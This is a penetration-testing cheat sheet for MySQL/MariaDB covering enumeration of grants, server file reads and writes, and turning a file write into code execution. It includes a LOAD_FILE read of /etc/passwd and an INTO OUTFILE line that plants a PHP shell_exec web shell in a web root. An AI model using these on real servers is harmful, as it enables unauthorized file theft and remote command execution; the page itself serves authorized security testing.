---
title: "MySQL & MariaDB Cheat Sheet: Enumeration, Access and Attack Paths"
description: "Inspect database access and FILE privileges, then distinguish server-side file reads, file writes and application-dependent code execution."
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# MySQL & MariaDB

**Default ports:** 3306/TCP classic protocol; 33060/TCP is a separate MySQL X Protocol endpoint

Inspect database access and FILE privileges, then distinguish server-side file reads, file writes and application-dependent code execution.

## Quick start

{% code title="Bash variables" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=3306
USER=analyst
```
{% endcode %}


{% code title="Identify MySQL and connect with a password prompt" overflow="wrap" %}
```bash
nmap -sV -p "$PORT" --script mysql-info "$TARGET"
mysql --protocol=TCP -h "$TARGET" -P "$PORT" -u "$USER" -p
```
{% endcode %}


<details open>

<summary>Identity, grants and application data</summary>

{% code title="SQL: inspect identity, privileges and file restrictions" overflow="wrap" %}
```sql
SELECT VERSION(), USER(), CURRENT_USER();
SHOW GRANTS;
SHOW VARIABLES LIKE 'secure_file_priv';
SHOW DATABASES;
```
{% endcode %}


{% code title="SQL: inspect one discovered database and table" overflow="wrap" %}
```sql
USE appdb;
SHOW TABLES;
DESCRIBE users;
SELECT * FROM users LIMIT 10;
```
{% endcode %}


`USER()` reports the connecting identity; `CURRENT_USER()` identifies the matched privilege account. Connection success does not imply access to every schema.

</details>

<details open>

<summary>Server-side file read and write</summary>

{% code title="SQL: read a file using LOAD_FILE" overflow="wrap" %}
```sql
SELECT LOAD_FILE('/etc/passwd');
```
{% endcode %}


Requires FILE privilege, an allowed server-side path, OS read access and a size within `max_allowed_packet`. A nonempty `secure_file_priv` restricts the directory; NULL disables these file operations. NULL output alone does not reveal which requirement failed.

{% code title="SQL: write a marker to an allowed directory" overflow="wrap" %}
```sql
SELECT 'mysql-audit' INTO OUTFILE '/var/lib/mysql-files/mysql-audit.txt';
```
{% endcode %}


Replace the path with the permitted directory. FILE privilege and OS write access are required, and the destination must not already exist. Remove the marker through an appropriate OS access path after the check.

</details>

<details open>

<summary>When a file write becomes code execution</summary>

A web-served executable path, a matching server-side handler, and access to the resulting URL are all required. On a confirmed PHP deployment with an unrestricted or matching file directory:

{% code title="SQL: write a minimal PHP execution proof" overflow="wrap" %}
```sql
SELECT '<?php echo shell_exec("id"); ?>' INTO OUTFILE '/var/www/html/mysql-audit.php';
```
{% endcode %}


Request the exact mapped URL and verify the returned identity; delete the proof file afterward. INTO OUTFILE alone is not generic MySQL RCE. Loading a UDF is a different, more intrusive path with plugin-directory, binary compatibility and function-creation requirements, so it is not the default technique here.

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| Access denied for user@host | Check the account host restriction, authentication plugin and password. |
| LOAD_FILE returns NULL | Check FILE privilege, full path, secure_file_priv, size and OS permissions. |
| The file is written but no code runs | Check HTTP mapping, extension handling and application runtime; a database write alone does not create an execution path. |

## References and next steps

- [MySQL LOAD_FILE requirements](https://dev.mysql.com/doc/refman/8.4/en/string-functions.html#function_load-file)
- [MySQL INTO OUTFILE behavior](https://dev.mysql.com/doc/refman/8.4/en/select-into.html)
- [MySQL FILE privilege](https://dev.mysql.com/doc/refman/8.4/en/privileges-provided.html#priv_file)
- [File reads in SQL injection: Union](../hackthebox/linux-medium/union-hackthebox-writeup.md)
- [HTB Academy file read/write examples](../hackthebox/academy-htb/web-penetration-tester/sql-injection-fundamentals.md)
